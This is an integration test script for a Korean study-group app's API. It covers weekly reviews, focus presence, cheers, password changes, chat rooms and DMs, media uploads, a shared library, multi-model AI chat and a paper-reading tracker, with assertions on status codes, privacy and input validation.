  ok(ma && ma.plans_done === 1 && ma.plans_total === 2 && ma.focus_mins === 45 && ma.english_mins === 40 && ma.study_mins === 85,
    `review numbers: plans ${ma?.plans_done}/${ma?.plans_total}, focus ${ma?.focus_mins}, english ${ma?.english_mins}, study ${ma?.study_mins}`);
  ok(ma?.diary_days === 1 && ma?.active_days === 5 && ma?.score_avg === rec.score && ma?.cheers === 0, `review numbers: diary ${ma?.diary_days}, active ${ma?.active_days}, score ${ma?.score_avg}`);
  ok(mb && mb.study_mins === 0 && mb.score_avg === null && r.data.mine === null, "review: zero row for idle member, mine null before AI");
  r = await call("b", "GET", "/review/week?week=" + W);
  ok(r.data.members?.find((m) => m.user_id === aid)?.study_mins === 85 && !JSON.stringify(r.data).includes("비밀 일기"), "b sees a's numbers only (no text)");
  r = await call("a", "GET", "/review/week?week=2027-W53"); ok(r.status === 400, "review: week that doesn't exist rejected");
  r = await call("a", "GET", "/review/week?week=2026-W53"); ok(r.status === 200 && r.data.from === "2026-12-28", "review: 2026 has a W53");
  r = await call("a", "GET", "/review/week?week=2026-40"); ok(r.status === 400, "review: bad week format rejected");
  r = await call("a", "POST", "/review/week/ai", { week: "nope" }); ok(r.status === 400, "review ai: bad week rejected before calling AI");
  r = await call("a", "POST", "/review/week/ai", { week: "2031-W02" }); ok(r.status === 400, "review ai: empty week → 400, no AI call");
});

// ---- 지금 공부 중 ----
await section("studying", async () => {
  const aid = (await call("a", "GET", "/me")).data.user.id;
  const t = Date.now();
  r = await call("a", "PUT", "/presence", { state: "focus", ends_at: t + 25 * 60e3, label: "비밀 과목" });
  ok(r.status === 200 && r.data.presence?.focus === true && !JSON.stringify(r.data).includes("비밀"), "presence focus set (label dropped)");
  const started = r.data.presence?.started_at;
  r = await call("b", "GET", "/presence"); const pa = r.data.members?.find((m) => m.user_id === aid);
  ok(r.status === 200 && typeof r.data.now === "number" && pa?.focus === true && pa.started_at === started, "b sees a is focusing");
  ok(pa && Object.keys(pa).sort().join() === "ends_at,focus,started_at,user_id", "presence members carry only user_id/focus/started_at/ends_at");
  r = await call("a", "PUT", "/presence", { state: "focus", ends_at: t + 30 * 60e3 }); ok(r.data.presence?.started_at === started, "presence: re-focus keeps started_at");
  r = await call("a", "PUT", "/presence", { state: "focus", ends_at: t - 1000 }); ok(r.status === 400, "presence: past ends_at rejected");
  r = await call("a", "PUT", "/presence", { state: "sleep" }); ok(r.status === 400, "presence: bad state rejected");
  r = await call("a", "PUT", "/presence", { state: "idle" }); ok(r.status === 200 && r.data.presence?.focus === false, "presence idle");
  r = await call("b", "GET", "/presence"); ok(r.data.members.find((m) => m.user_id === aid)?.focus === false, "b sees a idle");
  await call("a", "PUT", "/presence", { state: "focus", ends_at: Date.now() + 1200 });
  await new Promise((res) => setTimeout(res, 1600));
  r = await call("b", "GET", "/presence"); const ex = r.data.members.find((m) => m.user_id === aid);
  ok(ex?.focus === false && ex.started_at === null, "presence: expired focus reads as not focusing");
});

// ---- 응원 ----
await section("cheer", async () => {
  const aid = (await call("a", "GET", "/me")).data.user.id, bid = (await call("b", "GET", "/me")).data.user.id;
  r = await call("a", "POST", "/cheers", { to: bid }); ok(r.status === 201 && r.data.cheer?.to_id === bid, "cheer sent (201)");
  r = await call("a", "POST", "/cheers", { to: bid }); ok(r.status === 409, "cheer twice same day → 409");
  r = await call("a", "POST", "/cheers", { to: aid }); ok(r.status === 400, "cheer myself → 400");
  r = await call("a", "POST", "/cheers", { to: "no-such-user" }); ok(r.status === 404, "cheer unknown user → 404");
  r = await call("a", "POST", "/cheers", {}); ok(r.status === 400, "cheer without to → 400");
  r = await call("b", "GET", "/cheers"); ok(r.data.received?.length === 1 && r.data.received[0].from_id === aid && r.data.sent.length === 0, "b received a's cheer today");
  r = await call("a", "GET", "/cheers?day=" + r.data.day); ok(r.data.sent?.includes(bid) && r.data.received.length === 0, "a sees cheer as sent");
  r = await call("a", "GET", "/cheers?day=2026-02-30"); ok(r.status === 400, "cheers: impossible day rejected");
  r = await call("b", "GET", "/review/week"); ok(r.status === 200 && r.data.members.find((m) => m.user_id === bid)?.cheers >= 1, "review (this week) counts cheers received");
});

// ---- 첫 로그인 비밀번호 바꾸기 (must_change_pw) ----
// 로컬은 PASSWORDLESS=1 이라 이 표시를 무시해요. "x-trio-strict: 1" 헤더를 붙이면 배포본처럼 검사해요 (더 엄격해지기만 하는 테스트용 스위치).
await section("must-change-pw", async () => {
  const cu = "t_c" + tag, S = { "x-trio-strict": "1" };
  mk(cu, "테스트C", "password3");
  ok(d1(`SELECT must_change_pw FROM users WHERE username = '${cu}'`)[0]?.must_change_pw === 1, "add-user sets must_change_pw = 1 (D1)");
  r = await call("c", "POST", "/auth/login", { username: cu }); ok(r.status === 200 && r.data.user.must_change_pw === false, "PASSWORDLESS: login says must_change_pw false");
  r = await call("c", "GET", "/plans?periods=D:2026-09-28"); ok(r.status === 200, "PASSWORDLESS: not blocked");
  r = await call("c", "GET", "/me", null, S); ok(r.status === 200 && r.data.user.must_change_pw === true, "strict: /me says must_change_pw true");
  r = await call("c", "GET", "/plans?periods=D:2026-09-28", null, S);
  ok(r.status === 403 && r.data.must_change_password === true && r.data.error === "먼저 비밀번호를 바꿔 주세요.", "strict: other APIs blocked with must_change_password");
  r = await call("c", "PUT", "/presence", { state: "idle" }, S); ok(r.status === 403 && r.data.must_change_password === true, "strict: writes blocked too");
  r = await call("c", "GET", "/users", null, S); ok(r.status === 200, "strict: /users still open");
  r = await call("c", "PATCH", "/me", { display_name: "테스트C" }, S); ok(r.status === 200, "strict: PATCH /me still open");
  r = await call("c", "POST", "/auth/password", { current: "password3", next: "password3" }, S); ok(r.status === 400, "strict: same password rejected");
  r = await call("c", "POST", "/auth/password", { current: "password3", next: "1234567" }, S); ok(r.status === 400, "strict: short password rejected");
  r = await call("c", "POST", "/auth/password", { current: "password3", next: "fresh-pass-9" }, S); ok(r.status === 200, "strict: password changed");
  ok(d1(`SELECT must_change_pw FROM users WHERE username = '${cu}'`)[0]?.must_change_pw === 0, "password change clears must_change_pw (D1)");
  r = await call("c", "GET", "/plans?periods=D:2026-09-28", null, S); ok(r.status === 200, "strict: unblocked after change");
  r = await call("c", "GET", "/me", null, S); ok(r.data.user.must_change_pw === false, "strict: /me says must_change_pw false after change");
});

// ---- 비밀번호 바꾸기 ----
await section("password", async () => {
  let r = await call("a", "POST", "/auth/password", { current: "wrong-pass", next: "newpassword1" }); ok(r.status === 403, "password change: wrong current rejected");
  r = await call("a", "POST", "/auth/password", { current: "password1", next: "short" }); ok(r.status === 400, "password change: short new rejected");
  r = await call("a", "POST", "/auth/password", { current: "password1", next: "password1" }); ok(r.status === 400, "password change: same as current rejected");
  r = await call("x", "POST", "/auth/password", { current: "password1", next: "newpassword1" }); ok(r.status === 401, "password change: login required");
  await call("a2", "POST", "/auth/login", { username: "t_a" + tag });
  r = await call("a", "POST", "/auth/password", { current: "password1", next: "newpassword1" });
  ok(r.status === 200 && r.data.signed_out >= 1, "password changed, other sessions signed out: " + r.data.signed_out);
  r = await call("a2", "GET", "/me"); ok(r.status === 401, "other device logged out after change");
  r = await call("a", "GET", "/me"); ok(r.status === 200, "this device stays logged in");
  r = await call("a", "POST", "/auth/password", { current: "password1", next: "another-pass" }); ok(r.status === 403, "old password no longer works");
  r = await call("a", "POST", "/auth/password", { current: "newpassword1", next: "password1" }); ok(r.status === 200, "new password works (changed back)");
});

// ---- 대화방 · 창고 (v6) ----
r = await call("a", "GET", "/room"); ok(r.status === 200 && Array.isArray(r.data.messages) && typeof r.data.ai_name === "string" && typeof r.data.now === "number", "room: list shape · ai_name=" + r.data.ai_name);
const roomT0 = r.data.now;
r = await call("a", "POST", "/room", { body: "" }); ok(r.status === 400, "room: empty body 400");
r = await call("a", "POST", "/room", { body: "오늘 뭐 공부해?" }); ok(r.status === 201 && r.data.message.kind === "text" && !("ai" in r.data) && !("ai_error" in r.data), "room: plain message, no ai key");
const rm1 = r.data.message;
r = await call("a", "POST", "/room", { body: "@ai 한 줄로 인사해 줘" });
ok(r.status === 201 && r.data.message.body.startsWith("@ai"), "room: mention stored (ai " + (r.data.ai ? "answered" : r.data.ai_error ? "error: " + r.data.ai_error.slice(0, 40) : "skipped") + ")");
const rm2 = r.data.message, rmAi = r.data.ai;
if (!process.env.SKIP_AI) ok(!!rmAi && rmAi.kind === "ai" && rmAi.user_id === null && rmAi.reply_to === rm2.id, "room: ai reply saved: " + (rmAi?.body || r.data.ai_error || "").replace(/\s+/g, " ").slice(0, 60));
r = await call("b", "GET", "/room?since=" + rm1.created_at); ok(r.status === 200 && r.data.messages.every((m) => m.created_at > rm1.created_at) && r.data.messages.some((m) => m.id === rm2.id), "room: since returns only newer (" + r.data.messages.length + ")");
r = await call("b", "GET", "/room/unread"); const unreadB = r.data.unread; ok(unreadB >= 2, "room: b unread counts a's messages: " + unreadB);
r = await call("a", "GET", "/room/unread"); ok(r.data.unread === (rmAi ? 1 : 0), "room: a's own messages not counted (unread=" + r.data.unread + ")");
r = await call("b", "PUT", "/room/read", {}); ok(r.status === 200 && r.data.unread === 0, "room: read resets unread");
r = await call("b", "POST", "/room/ai", { message_id: rm1.id }); ok(r.status === 400, "room: retry on non-mention 400");
r = await call("b", "POST", "/room/ai", { message_id: "nope" }); ok(r.status === 404, "room: retry on missing 404");
r = await call("b", "DELETE", "/room/" + rm1.id); ok(r.status === 403, "room: delete other's 403");
r = await call("a", "DELETE", "/room/" + rm1.id); ok(r.status === 200, "room: delete own");
r = await call("a", "DELETE", "/room/" + rm1.id); ok(r.status === 404, "room: delete again 404");
r = await call("a", "PUT", "/room/settings", { ai_name: "a" }); ok(r.status === 400, "room: ai_name too short 400");
r = await call("a", "PUT", "/room/settings", { ai_name: "@마피아" }); ok(r.status === 400, "room: ai_name with @ 400");
r = await call("a", "PUT", "/room/settings", { ai_name: "   " }); ok(r.status === 400, "room: ai_name blank 400");
const prevAiName = (await call("a", "GET", "/room/settings")).data.ai_name;
r = await call("a", "PUT", "/room/settings", { ai_name: "테스트봇" + tag.slice(-2) });
ok(r.status === 200 && r.data.message.kind === "system" && r.data.message.body.includes("테스트A") && r.data.message.body.includes(r.data.ai_name), "room: settings → system message: " + r.data.message.body);
r = await call("b", "GET", "/room"); ok(r.data.ai_name === "테스트봇" + tag.slice(-2), "room: ai_name visible to b");
const sysMsgId = r.data.messages.find((m) => m.kind === "system")?.id;
r = await call("a", "DELETE", "/room/" + sysMsgId); ok(r.status === 403, "room: cannot delete system message");
r = await call("a", "PUT", "/room/settings", { ai_name: prevAiName }); ok(r.status === 200, "room: ai_name restored to " + prevAiName);

// 1:1 방: 두 사람만, 셋째는 403. 안 읽음은 방마다
mk("t_d" + tag, "테스트D", "password3"); r = await call("d", "POST", "/auth/login", { username: "t_d" + tag }); ok(r.status === 200, "room: third user login");
const uidA = (await call("a", "GET", "/me")).data.user.id, uidB = (await call("b", "GET", "/me")).data.user.id;
const dm = uidA < uidB ? `dm:${uidA}:${uidB}` : `dm:${uidB}:${uidA}`, dmRev = uidA < uidB ? `dm:${uidB}:${uidA}` : `dm:${uidA}:${uidB}`;
r = await call("a", "POST", "/room", { room: "dm:x:y", body: "hi" }); ok(r.status === 400, "room: bad room id 400");
r = await call("a", "POST", "/room", { room: dmRev, body: "hi" }); ok(r.status === 400, "room: unsorted dm id 400");
r = await call("a", "POST", "/room", { room: `dm:${uidA}:${uidA}`, body: "hi" }); ok(r.status === 400, "room: dm with self 400");
r = await call("a", "POST", "/room", { room: [uidA, "00000000-0000-4000-8000-000000000000"].sort().join(":").replace(/^/, "dm:"), body: "hi" }); ok(r.status === 403, "room: dm with someone outside my teams 403");
r = await call("a", "POST", "/room", { room: dm, body: "둘만 얘기하자" }); ok(r.status === 201 && r.data.message.room === dm, "room: dm message posted");
const dm1 = r.data.message;
r = await call("d", "GET", "/room?room=" + dm); ok(r.status === 403, "room: third user cannot read dm");
r = await call("d", "POST", "/room", { room: dm, body: "나도" }); ok(r.status === 403, "room: third user cannot post in dm");
r = await call("d", "PUT", "/room/read", { room: dm }); ok(r.status === 403, "room: third user cannot mark dm read");
r = await call("b", "GET", "/room?room=" + dm); ok(r.status === 200 && r.data.room === dm && r.data.messages.some((m) => m.id === dm1.id) && r.data.unread === 1, "room: b reads dm, unread=1");
r = await call("b", "GET", "/room"); ok(!r.data.messages.some((m) => m.id === dm1.id), "room: dm message not in 'all'");
r = await call("b", "GET", "/room/unread"); ok(r.data.rooms[dm] === 1 && r.data.unread === r.data.rooms.all && typeof r.data.total === "number", "room: unread per room · " + JSON.stringify(r.data.rooms));
r = await call("d", "GET", "/room/unread"); ok(!(dm in r.data.rooms) && "all" in r.data.rooms, "room: third user's rooms exclude others' dm");
r = await call("b", "PUT", "/room/read", { room: dm }); ok(r.status === 200 && r.data.rooms[dm] === 0, "room: read per room resets only that room");
r = await call("b", "POST", "/room", { body: "그룹에도 하나" }); ok(r.status === 201 && r.data.message.room === "all", "room: default room is 'all'");
const grp1 = r.data.message;
r = await call("b", "POST", "/room/ai", { message_id: dm1.id }); ok(r.status === 400, "room: dm retry rule same (non-mention 400)");

// 대화방 사진 · 영상: 파일 그대로 올리기 → kind image, 방 밖 사람은 403, 형식 검사, 지우면 파일도
await section("room-media", async () => {
  const png = Buffer.from("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==", "base64");
  const up = (who, room, buf, type, caption = "") => fetch(BASE + "/api/room/media?" + new URLSearchParams({ room, caption }), { method: "POST", headers: { "content-type": type, "x-trio": "1", cookie: jar[who] || "" }, body: buf }).then(async (x) => ({ status: x.status, data: await x.json().catch(() => null) }));
  const get = (who, key, h = {}) => fetch(BASE + "/api/room/media/" + encodeURIComponent(key), { headers: { cookie: jar[who] || "", ...h } });
  r = await up("a", dm, png, "image/png", "사진 하나");
  ok(r.status === 201 && r.data.message.kind === "image" && r.data.message.body === "사진 하나" && /^room-.+\.png$/.test(r.data.message.ref_id), "room media: png → image message");
  const im = r.data?.message || {};
  let f = await get("b", im.ref_id); ok(f.status === 200 && f.headers.get("content-type") === "image/png" && /private/.test(f.headers.get("cache-control") || "") && (await f.arrayBuffer()).byteLength === png.length, "room media: peer gets file (private)");
  f = await get("b", im.ref_id, { range: "bytes=0-3" }); ok(f.status === 206 && f.headers.get("content-range") === `bytes 0-3/${png.length}` && (await f.arrayBuffer()).byteLength === 4, "room media: range 206");
  f = await get("d", im.ref_id); ok(f.status === 403, "room media: outsider 403");
  r = await call("b", "GET", "/room?room=" + dm); ok(r.data.messages.some((m) => m.id === im.id && m.kind === "image") && r.data.unread >= 1, "room media: b sees image message, unread counts");
  r = await up("a", dm, Buffer.from("hello"), "text/plain"); ok(r.status === 400, "room media: wrong type 400");
  r = await up("a", dm, Buffer.from("not a png at all"), "image/png"); ok(r.status === 400, "room media: fake png (magic bytes) 400");
  r = await up("d", dm, png, "image/png"); ok(r.status === 403, "room media: outsider cannot upload");
  r = await call("a", "DELETE", "/room/" + im.id); ok(r.status === 200, "room media: delete");
  f = await get("a", im.ref_id); ok(f.status === 404, "room media: file gone after delete");
});

// 창고
r = await call("a", "POST", "/library/preview", {}); ok(r.status === 400, "library: preview needs url or title");
r = await call("a", "POST", "/library/preview", { url: "http://127.0.0.1:1/" }); ok(r.status === 400, "library: preview blocks private host");
r = await call("a", "POST", "/library/preview", { url: "ftp://example.com/x" }); ok(r.status === 400, "library: preview blocks non-http");
r = await call("a", "POST", "/library/preview", { url: "https://youtu.be/dQw4w9WgXcQ?t=3" });
ok(r.status === 200 && r.data.kind === "video" && r.data.video_id === "dQw4w9WgXcQ" && r.data.thumb.startsWith("https://i.ytimg.com/") && (r.data.title || r.data.warning), "library: youtube preview · " + (r.data.title || r.data.warning));
r = await call("a", "POST", "/library/preview", { title: "Clean Code" }); ok(r.status === 200 && r.data.kind === "book" && (r.data.candidates.length >= 1 || r.data.warning), "library: book preview · " + (r.data.author || r.data.warning));
// 진짜 창고와 겹치지 않게 이 실행만의 영상 아이디 (11자, 저장은 oEmbed 를 안 불러요)
const vid = ("t" + tag + "00000").slice(0, 11);
r = await call("a", "POST", "/library", { kind: "video", url: `https://www.youtube.com/watch?v=${vid}&t=9`, title: "테스트 영상 " + tag, share: true });
ok(r.status === 201 && r.data.item?.video_id === vid && r.data.item.url === `https://www.youtube.com/watch?v=${vid}` && r.data.item.thumb?.includes("hqdefault") && r.data.message?.kind === "share", "library: create video (url canonical) + share message");
if (r.status !== 201) { console.log("FAIL library: create failed (" + r.status + " " + (r.data?.error || "") + ") — 뒤 창고 검사를 건너뜀"); process.exitCode = 1; }
const li1 = r.data.item, shareMsg = r.data.message;
r = await call("b", "POST", "/library", { kind: "link", url: `https://youtu.be/${vid}`, title: "중복" }); ok(r.status === 409 && r.data.item?.id === li1?.id, "library: duplicate url 409 with existing item");
r = await call("a", "POST", "/library", { kind: "book", title: "테스트 책 " + tag, author: "저자", note: "읽고 싶어요" }); ok(r.status === 201 && r.data.item.my?.note === "읽고 싶어요" && r.data.item.my.state === null, "library: create book with note");
const li2 = r.data.item;
r = await call("a", "POST", "/library", { kind: "zine", title: "x" }); ok(r.status === 400, "library: bad kind 400");
r = await call("a", "POST", "/library", { kind: "link", title: "x", thumb: "http://a.b/c.png" }); ok(r.status === 400, "library: http thumb 400");
r = await call("b", "PUT", "/library/" + li1.id + "/mark", { state: "todo" }); ok(r.status === 200 && r.data.mark.state === "todo", "library: mark upsert todo");
r = await call("b", "PUT", "/library/" + li1.id + "/mark", { state: "done", note: "봤어요" }); ok(r.data.mark.state === "done" && r.data.mark.note === "봤어요", "library: mark update done+note");
r = await call("b", "PUT", "/library/" + li1.id + "/mark", { state: "doing" }); ok(r.data.mark.state === "doing" && r.data.mark.note === "봤어요", "library: state change keeps note");
r = await call("b", "PUT", "/library/" + li1.id + "/mark", { state: "bad" }); ok(r.status === 400, "library: bad state 400");
r = await call("b", "GET", "/library?kind=video"); const gi = r.data.items.find((i) => i.id === li1.id);
ok(r.status === 200 && gi && gi.marks.length === 1 && gi.my?.state === "doing" && !r.data.items.some((i) => i.kind !== "video"), "library: list kind filter + marks + my");
r = await call("a", "GET", "/library?q=" + encodeURIComponent("테스트 책")); ok(r.data.items.some((i) => i.id === li2.id) && !r.data.items.some((i) => i.id === li1.id), "library: q search");
r = await call("a", "GET", "/library?q=" + encodeURIComponent(tag)); ok(r.data.items.length >= 2 && r.data.items[0].id === li2.id, "library: newest first");
r = await call("b", "PUT", "/library/" + li1.id + "/mark", { state: null }); ok(r.status === 200 && r.data.mark === null, "library: mark null deletes");
r = await call("b", "GET", "/library?kind=video"); ok(r.data.items.find((i) => i.id === li1.id).marks.length === 0, "library: mark gone from list");
r = await call("b", "POST", "/library/" + li2.id + "/share"); ok(r.status === 201 && r.data.message.kind === "share" && r.data.message.item?.id === li2.id, "library: share by other member");
const shareMsg2 = r.data.message;
r = await call("a", "POST", "/library/" + li2.id + "/share", { room: dm }); ok(r.status === 201 && r.data.message.room === dm, "library: share into dm room");
const shareDm = r.data.message;
r = await call("d", "POST", "/library/" + li2.id + "/share", { room: dm }); ok(r.status === 403, "library: third user cannot share into others' dm");
r = await call("d", "POST", "/library", { kind: "link", title: "x", share: dm }); ok(r.status === 403, "library: create+share into forbidden dm 403 (nothing saved)");
r = await call("b", "GET", "/room?room=" + dm); ok(r.data.messages.find((m) => m.id === shareDm.id)?.item?.id === li2.id, "room: dm share carries item");
r = await call("a", "GET", "/room"); const sm = r.data.messages.find((m) => m.id === shareMsg.id);
ok(sm && sm.item && sm.item.id === li1.id && sm.item.kind === "video" && sm.item.url === li1.url && "thumb" in sm.item, "room: share message carries item");
r = await call("b", "DELETE", "/library/" + li1.id); ok(r.status === 403, "library: delete by non-owner 403");
r = await call("a", "DELETE", "/library/" + li1.id); ok(r.status === 200, "library: delete own");
r = await call("a", "GET", "/room"); ok(r.data.messages.find((m) => m.id === shareMsg.id)?.item === null, "room: share message item:null after delete");
r = await call("a", "DELETE", "/library/" + li2.id); ok(r.status === 200, "library: delete book");
// 정리: 이 시험이 만든 방 메시지 지우기 (AI·system 은 내 것이 아니라 API 로는 못 지워요 → 아래 D1 청소)
for (const id of [rm2.id, shareMsg.id, dm1.id, shareDm.id]) await call("a", "DELETE", "/room/" + id);
for (const id of [shareMsg2.id, grp1.id]) await call("b", "DELETE", "/room/" + id);
execFileSync("npx", ["wrangler", "d1", "execute", "dsm-mafia", "--local", "--command", `DELETE FROM room_messages WHERE created_at >= ${roomT0} AND user_id IS NULL`], { stdio: "ignore" });
r = await call("a", "GET", "/room?since=" + (roomT0 - 1)); const dmLeft = (await call("a", "GET", "/room?room=" + dm + "&since=" + (roomT0 - 1))).data.messages.length;
ok(r.data.messages.length === 0 && dmLeft === 0, "room: test messages cleaned up");

// ---- AI ----
r = await call("a", "GET", "/ai/models"); ok(r.data.models.length >= 5, "ai models: " + r.data.models.filter((m) => m.available).map((m) => m.id).join(","));
async function ask(model, message, chat_id) {
  const res = await fetch(BASE + "/api/ai/chat", { method: "POST", headers: { "content-type": "application/json", "x-trio": "1", cookie: jar.a },
    body: JSON.stringify({ model, message, chat_id, day: "2026-09-28", time: "10:00", periods: { day: "D:2026-09-28", year: "Y:2026" } }) });
  const text = await res.text();
  const ev = text.split("\n\n").filter((b) => b.startsWith("data: ")).map((b) => JSON.parse(b.slice(6)));
  return { status: res.status, ev, out: (m) => ev.filter((e) => e.type === "delta" && e.model === m).map((e) => e.text).join("") };
}
await section("ai", async () => {
  let a = await ask("all", "[[자료구조]] 노트 기준으로 스택을 한 문장으로 설명해 줘");
  const meta = a.ev.find((e) => e.type === "meta");
  ok(a.status === 200 && meta?.chat_id, "ai stream started");
  ok(["gemini", "groq", "cohere"].every((m) => meta?.targets?.includes(m)), "ai compare = " + (meta?.targets || []).join("+"));
  for (const m of meta?.targets || []) {
    const err = a.ev.find((e) => e.type === "error" && e.model === m);
    ok(a.out(m).length > 5, `ai ${m} answered: ${(a.out(m) || err?.message || "").replace(/\s+/g, " ").slice(0, 60)}`);
  }
  a = await ask("gemini", "방금 설명을 5단어 이내로 줄여 줘", meta.chat_id);
  ok(a.out("gemini").length > 0, "ai follow-up in same chat");
  r = await call("a", "GET", "/ai/chats/" + meta.chat_id); ok(r.data.messages.length >= 4, "chat saved: " + r.data.messages.length + " messages");
  // 새 회사 넷 (Zhipu · OpenRouter · Kilo · Ollama): 한 마디씩. 한도(429)면 PASS 로 표시만, 서버에 키가 없으면 건너뜀
  const avail = Object.fromEntries((await call("a", "GET", "/ai/models")).data.models.map((m) => [m.id, m.available]));
  for (const m of ["zhipu", "openrouter", "kilo", "ollama"]) {
    if (!avail[m]) { console.log(`SKIP ai ${m}: 서버에 키가 없어요 (.dev.vars 를 읽은 뒤 다시 시작해야 해요)`); continue; }
    const x = await ask(m, "한 단어로 인사해 줘");
    const err = x.ev.find((e) => e.type === "error" && e.model === m), done = x.ev.find((e) => e.type === "done" && e.model === m);
    const limited = err && /한도|429|붐벼/.test(err.message);
    ok(x.out(m).length > 0 || limited, `ai ${m} answered: ${(x.out(m) || err?.message || "").replace(/\s+/g, " ").slice(0, 60)}${limited ? " (한도 → PASS 표시만)" : ""}${done?.used ? " · " + done.used : ""}`);
    const mm = x.ev.find((e) => e.type === "meta"); if (mm?.chat_id) await call("a", "DELETE", "/ai/chats/" + mm.chat_id);
  }
  r = await call("b", "GET", "/ai/chats/" + meta.chat_id); ok(r.status === 404, "chat private to owner");
  // AI 두뇌: 대화 → 개념 노트 + 목차, 전체 정리 → 주제·태그·링크를 노트에 써넣기
  r = await call("a", "POST", "/ai/generate", { chat_id: meta.chat_id });
  ok(r.status === 201 && r.data.notes?.length >= 1 && r.data.moc_id, `ai generate from chat: ${r.data.topic || r.data.error} · ${r.data.notes?.length || 0} notes`);
  r = await call("a", "POST", "/ai/organize", {});
  ok(r.status === 200 && r.data.updated >= 1, `ai organize: ${r.data.updated || r.data.error} notes → ${(r.data.topics || []).join(", ")}`);
  r = await call("a", "GET", "/graph"); ok(r.data.nodes.some((n) => n.topic), "graph nodes carry topics");
  const org = r.data.nodes.find((n) => n.topic && !n.title.startsWith("MOC · "));
  r = await call("a", "GET", "/notes/" + org.id); ok(r.data.note.body.includes("<!-- ai:start -->") && r.data.tags.length >= 1, "ai block written into note");
  r = await call("a", "POST", "/ai/organize", {}); ok(r.status === 200 && (r.data.updated >= 1), "ai organize again (block replaced, not duplicated)");
  r = await call("a", "GET", "/notes/" + org.id); ok((r.data.note.body.match(/<!-- ai:start -->/g) || []).length === 1, "only one ai block");
  r = await call("b", "POST", "/ai/organize", { note_id: org.id }); ok(r.status === 404 || r.status === 400, "cannot organize someone else's note");
  r = await call("a", "DELETE", "/ai/chats/" + meta.chat_id); ok(r.status === 200, "delete chat");
  // 주간 회고 AI: 내 기록만으로 4~8줄, 일기 본문은 안 보냄
  r = await call("a", "POST", "/review/week/ai", { week: "2027-W10" });
  const lines = (r.data.review?.body || "").split("\n");
  ok(r.status === 200 && lines.length >= 1 && lines.length <= 8 && r.data.review.created_at > 0, `review ai: ${lines.length} lines · ${(lines[0] || r.data.error || "").slice(0, 50)}`);
  r = await call("a", "GET", "/review/week?week=2027-W10"); ok(r.data.mine?.body === lines.join("\n"), "review ai saved as mine");
  r = await call("b", "GET", "/review/week?week=2027-W10"); ok(r.data.mine === null, "review text private to owner");
  r = await call("a", "POST", "/review/week/ai", { week: "2027-W10" }); ok(r.status === 429, "review ai: regenerate too fast → 429");
  // 이미지: 빨간 8x8 PNG → 이미지 읽기 단계가 먼저 돌고 답에 색이 나와요
  const { deflateSync, crc32 } = await import("node:zlib");
  const chunk = (t, d) => { const len = Buffer.alloc(4); len.writeUInt32BE(d.length); const crc = Buffer.alloc(4); crc.writeUInt32BE(crc32(Buffer.concat([Buffer.from(t), d])) >>> 0); return Buffer.concat([len, Buffer.from(t), d, crc]); };
  const ihdr = Buffer.alloc(13); ihdr.writeUInt32BE(8, 0); ihdr.writeUInt32BE(8, 4); ihdr[8] = 8; ihdr[9] = 2;
  const rows = Buffer.concat(Array.from({ length: 8 }, () => Buffer.concat([Buffer.from([0]), Buffer.from(Array(8).fill([255, 0, 0]).flat())])));
  const RED = "data:image/png;base64," + Buffer.concat([Buffer.from([137, 80, 78, 71, 13, 10, 26, 10]), chunk("IHDR", ihdr), chunk("IDAT", deflateSync(rows)), chunk("IEND", Buffer.alloc(0))]).toString("base64");
  r = await call("a", "POST", "/ai/ask", { note_id: n1, question: "이 이미지는 무슨 색이야? 한 단어로", images: [RED] });
  ok(r.status === 200 && r.data.steps?.[0]?.name === "read_image" && /빨|red|적색/i.test(r.data.text), "images: ai/ask reads image → " + String(r.data.text || r.data.error).replace(/\s+/g, " ").slice(0, 40));
  // 에이전트: 글에 링크가 있으면 먼저 읽어요 (AI 비서도)
  r = await call("a", "POST", "/ai/command", { text: "https://example.com 이 페이지 제목이 뭐야? 계획은 넣지 마", today: "2027-03-01", day: "2027-03-01" });
  ok(r.status === 200 && r.data.steps?.some((x) => x.name === "read_page") && !r.data.changed, "agent: ai/command reads link → " + String(r.data.text || r.data.error).replace(/\s+/g, " ").slice(0, 50));
  // 대화방 AI: 이름을 부르면 kind 'ai' 메시지가 같이 와요 (방 안의 것만 봄)
  const aiName = (await call("a", "GET", "/room/settings")).data.ai_name;
  r = await call("a", "POST", "/room", { body: `@${aiName} 안녕, 한 줄로 인사해줘` });
  ok(r.status === 201 && r.data.ai?.kind === "ai" && r.data.ai.body.length > 0, "room ai: " + (r.data.ai?.body || r.data.ai_error || "").replace(/\s+/g, " ").slice(0, 60));
  r = await call("a", "POST", "/room/ai", { message_id: r.data.message.id }); ok(r.status === 200 && r.data.ai?.kind === "ai", "room ai: retry makes another reply");
  r = await call("a", "POST", "/room/ai", { message_id: r.data.ai.reply_to }); ok(r.status === 429, "room ai: retry too fast → 429");
  execFileSync("npx", ["wrangler", "d1", "execute", "dsm-mafia", "--local", "--command", "DELETE FROM room_messages WHERE created_at >= " + roomT0], { stdio: "ignore" });
}, { tags: ["ai-real"] });
// (SKIP_AI=1 · AI_MOCK=1 이면 위 구역은 SKIP 으로 찍혀요)


// ---------- 논문 스프린트 ----------
await section("papers", async () => {
  const D = { "x-papers-now": "2026-10-02" };
  const aId = (await call("a", "GET", "/me")).data.user.id;
  const mine = (d) => d.members.find((m) => m.user_id === aId); // 이름은 겹칠 수 있어서 id 로
  r = await call("a", "PUT", "/papers/check", { paper: "yolov10", step: "read", done: true }, D);
  ok(r.status === 200 && mine(r.data)?.checks.yolov10?.read > 0, "papers: check read");
  r = await call("a", "PUT", "/papers/check", { paper: "nope", step: "read", done: true }, D); ok(r.status === 400, "papers: unknown paper → 400");
  r = await call("a", "PUT", "/papers/check", { paper: "yolov10", step: "sleep", done: true }, D); ok(r.status === 400, "papers: unknown step → 400");
  r = await call("a", "POST", "/papers/quiz", { paper: "yolov10", correct: 3 }, D); ok(r.status === 200 && !r.data.passed && !mine(r.data).checks.yolov10?.quiz, "papers: quiz 3/5 does not check");
  r = await call("a", "POST", "/papers/quiz", { paper: "yolov10", correct: 5 }, D); ok(r.data.passed && mine(r.data).checks.yolov10.quiz_score === 5, "papers: quiz 5/5 checks with score");
  r = await call("a", "POST", "/papers/quiz", { paper: "yolov10", correct: 4 }, D); ok(mine(r.data).checks.yolov10.quiz_score === 5, "papers: quiz keeps best score");
  r = await call("b", "GET", "/papers/progress", null, D); ok(r.status === 200 && mine(r.data)?.done === 2 && r.data.total === 48, "papers: friend sees my progress");
